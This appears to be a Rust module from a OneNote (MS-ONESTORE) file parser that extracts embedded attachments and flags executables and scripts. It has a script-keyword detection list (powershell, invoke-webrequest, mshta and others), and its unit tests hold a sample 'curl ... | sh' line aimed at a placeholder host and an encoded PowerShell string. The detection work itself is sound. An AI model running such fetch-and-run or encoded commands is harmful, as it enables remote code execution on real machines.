    // Verify exact 16-byte footer GUID at standard MS-ONESTORE 8-byte FileData padding,
    // whole-object 8-byte alignment, or unpadded boundary.
    let padded_data_end = 36usize
        .checked_add((payload_len + 7) & !7)
        .ok_or(OneStoreError::InvalidFileDataStoreObject)?;
    let aligned_total_end = (payload_end + 7) & !7;
    let footer_candidates = [padded_data_end, payload_end, aligned_total_end];
    let footer_matched = footer_candidates.iter().any(|&off| {
        off.checked_add(16)
            .and_then(|end| slice.get(off..end))
            .is_some_and(|f| f == GUID_FILE_DATA_STORE_FOOTER)
    });
    if !footer_matched {
        return Err(OneStoreError::InvalidFileDataStoreObject);
    }

    let payload = &slice[36..payload_end];
    let sha256 = hex::encode(Sha256::digest(payload));
    let effective_ext = extension.clone().or_else(|| {
        filename
            .as_deref()
            .and_then(|name| name.rsplit_once('.'))
            .map(|(_, e)| format!(".{e}"))
    });
    let (detected_type, magic_exec) = sniff_payload_type(payload, effective_ext.as_deref());
    let ext_exec = effective_ext
        .as_deref()
        .is_some_and(is_executable_or_script_extension)
        || filename
            .as_deref()
            .and_then(|n| n.rsplit_once('.'))
            .is_some_and(|(_, e)| is_executable_or_script_extension(e));

    Ok(ExtractedEmbedded {
        filename,
        extension: effective_ext,
        source_filepath,
        detected_type,
        size: cb_length,
        offset: base_offset,
        payload_offset: base_offset + 36,
        sha256,
        is_executable_or_script: magic_exec || ext_exec,
        file_data_guid,
        section_guid,
        timestamp: None,
    })
}

/// Magic-byte and script-signature sniffer returning `(detected_type, is_executable_or_script)`.
pub fn sniff_payload_type(payload: &[u8], extension: Option<&str>) -> (String, bool) {
    let ext_lower = extension
        .map(|e| e.trim_start_matches('.').to_ascii_lowercase())
        .unwrap_or_default();

    if payload.starts_with(b"%PDF-") {
        return ("application/pdf".to_owned(), false);
    }
    if payload.starts_with(b"\x89PNG\r\n\x1a\n") {
        return ("image/png".to_owned(), false);
    }
    if payload.starts_with(&[0xFF, 0xD8, 0xFF]) {
        return ("image/jpeg".to_owned(), false);
    }
    if payload.starts_with(b"GIF87a") || payload.starts_with(b"GIF89a") {
        return ("image/gif".to_owned(), false);
    }
    if payload.len() >= 12 && &payload[0..4] == b"RIFF" && &payload[8..12] == b"WEBP" {
        return ("image/webp".to_owned(), false);
    }
    if payload.len() >= 14 && payload.starts_with(b"BM") && ext_lower == "bmp" {
        return ("image/bmp".to_owned(), false);
    }
    if payload.starts_with(b"\x7FELF") {
        return ("application/x-elf".to_owned(), true);
    }
    if payload.starts_with(b"MZ") {
        // Verify PE signature if e_lfanew points inside buffer, or classify as DOS/PE executable.
        if payload.len() >= 0x40 {
            let pe_off =
                u32::from_le_bytes([payload[0x3C], payload[0x3D], payload[0x3E], payload[0x3F]])
                    as usize;
            if pe_off + 4 <= payload.len() && &payload[pe_off..pe_off + 4] == b"PE\0\0" {
                return ("application/vnd.microsoft.portable-executable".to_owned(), true);
            }
        }
        return ("application/x-dosexec".to_owned(), true);
    }
    // Windows Shell Link (.lnk) header: HeaderSize=0x4C + CLSID {00021401-0000-0000-C000-000000000046}.
    if payload.len() >= 20
        && payload.starts_with(&[
            0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
        ])
    {
        return ("application/x-ms-shortcut".to_owned(), true);
    }
    if payload.starts_with(b"ITSF") {
        return ("application/vnd.ms-htmlhelp".to_owned(), true);
    }
    if payload.starts_with(b"PK\x03\x04") || payload.starts_with(b"PK\x05\x06") {
        return match ext_lower.as_str() {
            "jar" | "apk" => ("application/java-archive".to_owned(), true),
            "docx" | "xlsx" | "pptx" => (
                "application/vnd.openxmlformats-officedocument".to_owned(),
                false,
            ),
            _ => ("application/zip".to_owned(), false),
        };
    }
    if payload.starts_with(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        let is_installer = matches!(ext_lower.as_str(), "msi" | "msp");
        return ("application/x-ole-storage".to_owned(), is_installer);
    }

    // Text/script inspection on leading prefix (bounded to 4 KiB).
    let prefix = &payload[..payload.len().min(4096)];
    if let Ok(text) = std::str::from_utf8(prefix) {
        let trimmed = text.trim_start_matches('\u{feff}').trim_start();
        let lower = trimmed.to_ascii_lowercase();
        if trimmed.starts_with("#!") {
            return ("text/x-shellscript".to_owned(), true);
        }
        if lower.contains("<hta:application") || lower.contains("<script") {
            return ("application/hta".to_owned(), true);
        }
        if lower.starts_with("@echo off")
            || lower.contains("powershell")
            || lower.contains("invoke-expression")
            || lower.contains("invoke-webrequest")
            || lower.contains("wscript.shell")
            || lower.contains("createobject(")
            || lower.contains("cmd.exe /c")
            || lower.contains("mshta ")
        {
            return ("text/x-script".to_owned(), true);
        }
        if is_executable_or_script_extension(&ext_lower) {
            return ("text/x-script".to_owned(), true);
        }
        if !prefix.is_empty()
            && prefix
                .iter()
                .all(|&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..=0x7E).contains(&b))
        {
            return ("text/plain".to_owned(), false);
        }
    }

    ("application/octet-stream".to_owned(), false)
}

fn is_executable_or_script_extension(ext: &str) -> bool {
    let clean = ext.trim().trim_start_matches('.').to_ascii_lowercase();
    matches!(
        clean.as_str(),
        "exe"
            | "dll"
            | "scr"
            | "com"
            | "pif"
            | "cpl"
            | "msi"
            | "msp"
            | "bat"
            | "cmd"
            | "ps1"
            | "psm1"
            | "psd1"
            | "vbs"
            | "vbe"
            | "js"
            | "jse"
            | "wsf"
            | "wsh"
            | "hta"
            | "lnk"
            | "chm"
            | "jar"
            | "sh"
            | "py"
            | "rb"
            | "pl"
            | "iso"
            | "img"
            | "vhd"
            | "vhdx"
            | "reg"
            | "inf"
            | "msc"
            | "application"
            | "appref-ms"
    )
}

fn extract_guid_from_ref(s: &str) -> Option<[u8; 16]> {
    let start = s.find('{')?;
    let end = s[start + 1..].find('}')? + start + 1;
    parse_guid_str(&s[start + 1..end])
}

fn parse_guid_str(s: &str) -> Option<[u8; 16]> {
    let parts: Vec<&str> = s.split('-').collect();
    if parts.len() != 5 {
        return None;
    }
    let d1 = u32::from_str_radix(parts[0], 16).ok()?;
    let d2 = u16::from_str_radix(parts[1], 16).ok()?;
    let d3 = u16::from_str_radix(parts[2], 16).ok()?;
    let d4_hi = u16::from_str_radix(parts[3], 16).ok()?;
    let d4_lo = hex::decode(parts[4]).ok()?;
    if parts[0].len() != 8
        || parts[1].len() != 4
        || parts[2].len() != 4
        || parts[3].len() != 4
        || d4_lo.len() != 6
    {
        return None;
    }
    let mut out = [0u8; 16];
    out[0..4].copy_from_slice(&d1.to_le_bytes());
    out[4..6].copy_from_slice(&d2.to_le_bytes());
    out[6..8].copy_from_slice(&d3.to_le_bytes());
    out[8..10].copy_from_slice(&d4_hi.to_be_bytes());
    out[10..16].copy_from_slice(&d4_lo);
    Some(out)
}

fn decode_utf16le(bytes: &[u8]) -> String {
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let trimmed = units
        .iter()
        .rposition(|&u| u != 0)
        .map(|end| &units[..=end])
        .unwrap_or(&[]);
    String::from_utf16_lossy(trimmed)
        .replace('\0', "")
        .trim()
        .to_owned()
}

fn decode_ascii_or_utf8(bytes: &[u8]) -> String {
    let trimmed = bytes
        .iter()
        .rposition(|&b| b != 0)
        .map(|end| &bytes[..=end])
        .unwrap_or(&[]);
    String::from_utf8_lossy(trimmed)
        .replace('\0', "")
        .trim()
        .to_owned()
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn check_cancel(cancelled: &AtomicBool) -> Result<(), OneStoreError> {
    if cancelled.load(Ordering::Relaxed) {
        Err(OneStoreError::Cancelled)
    } else {
        Ok(())
    }
}

fn read_u16(data: &[u8], offset: usize) -> Result<u16, OneStoreError> {
    let end = offset.checked_add(2).ok_or(OneStoreError::Truncated)?;
    let slice = data.get(offset..end).ok_or(OneStoreError::Truncated)?;
    Ok(u16::from_le_bytes([slice[0], slice[1]]))
}

fn read_u32(data: &[u8], offset: usize) -> Result<u32, OneStoreError> {
    let end = offset.checked_add(4).ok_or(OneStoreError::Truncated)?;
    let slice = data.get(offset..end).ok_or(OneStoreError::Truncated)?;
    Ok(u32::from_le_bytes([slice[0], slice[1], slice[2], slice[3]]))
}

fn read_u64(data: &[u8], offset: usize) -> Result<u64, OneStoreError> {
    let end = offset.checked_add(8).ok_or(OneStoreError::Truncated)?;
    let slice = data.get(offset..end).ok_or(OneStoreError::Truncated)?;
    Ok(u64::from_le_bytes([
        slice[0], slice[1], slice[2], slice[3], slice[4], slice[5], slice[6], slice[7],
    ]))
}

fn read_guid(data: &[u8], offset: usize) -> Result<[u8; 16], OneStoreError> {
    let end = offset.checked_add(16).ok_or(OneStoreError::Truncated)?;
    let slice = data.get(offset..end).ok_or(OneStoreError::Truncated)?;
    let mut out = [0u8; 16];
    out.copy_from_slice(slice);
    Ok(out)
}

fn read_extended_guid(data: &[u8], offset: usize) -> Result<ExtendedGuid, OneStoreError> {
    let guid = read_guid(data, offset)?;
    let n = read_u32(data, offset + 16)?;
    Ok(ExtendedGuid { guid, n })
}

fn read_fcr64x32(data: &[u8], offset: usize) -> Result<FileChunkReference, OneStoreError> {
    let stp = read_u64(data, offset)?;
    let cb = u64::from(read_u32(data, offset + 8)?);
    Ok(FileChunkReference { stp, cb })
}

// ============================================================================
// Synthetic MS-ONESTORE fixture builder helpers (used by unit & protocol tests)
// ============================================================================

/// Encode an `ObjectSpaceObjectPropSet` chunk with optional OID stream and typed properties.
pub fn build_object_space_prop_set(oids: &[u32], props: &[(u32, Vec<u8>)]) -> Vec<u8> {
    let mut out = Vec::new();
    // OIDs stream header: count + OsidStreamNotPresent (0x8000_0000).
    let oids_hdr = (oids.len() as u32) | 0x8000_0000;
    out.extend_from_slice(&oids_hdr.to_le_bytes());
    for oid in oids {
        out.extend_from_slice(&oid.to_le_bytes());
    }
    // PropertySet: cProperties + rgPrids + rgData.
    out.extend_from_slice(&(props.len() as u16).to_le_bytes());
    for (prid, _) in props {
        out.extend_from_slice(&prid.to_le_bytes());
    }
    for (_, val_bytes) in props {
        out.extend_from_slice(val_bytes);
    }
    out
}

/// Encode a `FourBytesOfLengthFollowedByData` UTF-16LE property value.
pub fn encode_prop_utf16le(s: &str) -> Vec<u8> {
    let mut utf16 = Vec::with_capacity(s.len() * 2);
    for unit in s.encode_utf16() {
        utf16.extend_from_slice(&unit.to_le_bytes());
    }
    let mut out = Vec::with_capacity(4 + utf16.len());
    out.extend_from_slice(&(utf16.len() as u32).to_le_bytes());
    out.extend_from_slice(&utf16);
    out
}

/// Encode a `FourBytesOfLengthFollowedByData` ASCII/UTF-8 property value.
pub fn encode_prop_ascii(s: &str) -> Vec<u8> {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(4 + bytes.len());
    out.extend_from_slice(&(bytes.len() as u32).to_le_bytes());
    out.extend_from_slice(bytes);
    out
}

/// Encode a `StringInStorageBuffer` (`cch: u32` + UTF-16LE code units).
pub fn encode_string_in_storage_buffer(s: &str) -> Vec<u8> {
    let units: Vec<u16> = s.encode_utf16().collect();
    let mut out = Vec::with_capacity(4 + units.len() * 2);
    out.extend_from_slice(&(units.len() as u32).to_le_bytes());
    for unit in units {
        out.extend_from_slice(&unit.to_le_bytes());
    }
    out
}

/// Build a single `FileNode` with `StpFormat=0` (8B stp) and `CbFormat=0` (4B cb) when `fcr` is present.
pub fn build_file_node(
    id: u16,
    base_type: u8,
    fcr: Option<FileChunkReference>,
    payload: &[u8],
) -> Vec<u8> {
    let mut body = Vec::new();
    if let Some(r) = fcr {
        body.extend_from_slice(&r.stp.to_le_bytes());
        body.extend_from_slice(&(r.cb as u32).to_le_bytes());
    }
    body.extend_from_slice(payload);
    let total_size = 4 + body.len();
    let hdr: u32 = u32::from(id & 0x03FF)
        | (((total_size as u32) & 0x1FFF) << 10)
        | (u32::from(base_type & 0x0F) << 27);
    let mut out = Vec::with_capacity(total_size);
    out.extend_from_slice(&hdr.to_le_bytes());
    out.extend_from_slice(&body);
    out
}

/// Build a `FileNodeListFragment` wrapping `nodes_bytes` with optional `next_fragment`.
pub fn build_file_node_list_fragment(
    list_id: u32,
    seq: u32,
    nodes_bytes: &[u8],
    next_fragment: Option<FileChunkReference>,
) -> Vec<u8> {
    let mut out = Vec::with_capacity(16 + nodes_bytes.len() + 24);
    out.extend_from_slice(&FILE_NODE_LIST_HEADER_MAGIC.to_le_bytes());
    out.extend_from_slice(&list_id.to_le_bytes());
    out.extend_from_slice(&seq.to_le_bytes());
    out.extend_from_slice(nodes_bytes);
    // ChunkTerminatorFND (0x0FF).
    out.extend_from_slice(&u32::from(FND_CHUNK_TERMINATOR).to_le_bytes());
    let next = next_fragment.unwrap_or(FileChunkReference {
        stp: u64::MAX,
        cb: 0,
    });
    out.extend_from_slice(&next.stp.to_le_bytes());
    out.extend_from_slice(&(next.cb as u32).to_le_bytes());
    out.extend_from_slice(&FILE_NODE_LIST_FOOTER_MAGIC.to_le_bytes());
    out
}

/// Build a valid `FileDataStoreObject` wrapping `payload` with 8-byte padding and exact header/footer GUIDs.
pub fn build_file_data_store_object(payload: &[u8]) -> Vec<u8> {
    let padded_len = (payload.len() + 7) & !7;
    let mut out = Vec::with_capacity(36 + padded_len + 16);
    out.extend_from_slice(&GUID_FILE_DATA_STORE_HEADER);
    out.extend_from_slice(&(payload.len() as u64).to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&0u64.to_le_bytes());
    out.extend_from_slice(payload);
    out.resize(36 + padded_len, 0);
    out.extend_from_slice(&GUID_FILE_DATA_STORE_FOOTER);
    out
}

/// Build a 1024-byte MS-ONESTORE header.
pub fn build_onestore_header(
    guid_file_type: [u8; 16],
    guid_file: [u8; 16],
    fcr_root: FileChunkReference,
    expected_file_len: u64,
) -> [u8; HEADER_LEN] {
    let mut hdr = [0u8; HEADER_LEN];
    hdr[0x000..0x010].copy_from_slice(&guid_file_type);
    hdr[0x010..0x020].copy_from_slice(&guid_file);
    hdr[0x030..0x040].copy_from_slice(&GUID_FILE_FORMAT_ONESTORE);
    hdr[0x040..0x044].copy_from_slice(&0x0000_002Au32.to_le_bytes());
    hdr[0x094..0x09C].copy_from_slice(&u64::MAX.to_le_bytes());
    hdr[0x0A0..0x0A8].copy_from_slice(&u64::MAX.to_le_bytes());
    hdr[0x0AC..0x0B4].copy_from_slice(&fcr_root.stp.to_le_bytes());
    hdr[0x0B4..0x0B8].copy_from_slice(&(fcr_root.cb as u32).to_le_bytes());
    hdr[0x0B8..0x0C0].copy_from_slice(&u64::MAX.to_le_bytes());
    hdr[0x0C4..0x0CC].copy_from_slice(&expected_file_len.to_le_bytes());
    hdr
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn guid_formatting_matches_microsoft_mixed_endian() {
        assert_eq!(
            format_guid(&GUID_FILE_TYPE_SECTION),
            "{7B5C52E4-D88C-4DA7-AEB1-5378D02996D3}"
        );
        assert_eq!(
            format_guid(&GUID_FILE_TYPE_TOC),
            "{43FF2FA1-EFD9-4C76-9EE2-10EA5722765F}"
        );
        assert_eq!(
            format_guid(&GUID_FILE_FORMAT_ONESTORE),
            "{109ADD3F-911B-49F5-A5D0-1791EDC8AED8}"
        );
        assert_eq!(
            format_guid(&GUID_FILE_DATA_STORE_HEADER),
            "{BDC15E72-A1FA-424C-8C35-380923484863}"
        );
        assert_eq!(
            format_guid(&GUID_FILE_DATA_STORE_FOOTER),
            "{71FBA722-0F79-4A0B-BB13-899256426B24}"
        );
    }

    #[test]
    fn time32_and_filetime_conversions() {
        // Time32 = 1 -> 1980-01-01T00:00:01Z
        assert_eq!(
            time32_to_rfc3339(1).as_deref(),
            Some("1980-01-01T00:00:01Z")
        );
        // 2026-01-15T12:30:45Z -> unix 1768480245 -> time32 = 1768480245 - 315532800 = 1452947445
        assert_eq!(
            time32_to_rfc3339(1_452_947_445).as_deref(),
            Some("2026-01-15T12:30:45Z")
        );
        // FILETIME for 2026-01-15T12:30:45Z
        let ft = FILETIME_UNIX_EPOCH_TICKS + 1_768_480_245u64 * 10_000_000;
        assert_eq!(
            filetime_to_rfc3339(ft).as_deref(),
            Some("2026-01-15T12:30:45Z")
        );
        assert_eq!(time32_to_rfc3339(0), None);
        assert_eq!(filetime_to_rfc3339(0), None);
    }

    #[test]
    fn payload_type_sniffing_flags_executables_and_scripts() {
        assert_eq!(
            sniff_payload_type(b"%PDF-1.7\n...", Some(".pdf")),
            ("application/pdf".to_owned(), false)
        );
        assert_eq!(
            sniff_payload_type(b"\x89PNG\r\n\x1a\nrest", None),
            ("image/png".to_owned(), false)
        );
        assert_eq!(
            sniff_payload_type(b"MZ\x90\x00dummy", Some(".bin")),
            ("application/x-dosexec".to_owned(), true)
        );
        assert_eq!(
            sniff_payload_type(b"@echo off\r\npowershell -enc AAAA", Some(".bat")),
            ("text/x-script".to_owned(), true)
        );
        assert_eq!(
            sniff_payload_type(b"#!/bin/sh\ncurl http://example.invalid | sh", None),
            ("text/x-shellscript".to_owned(), true)
        );
    }
}
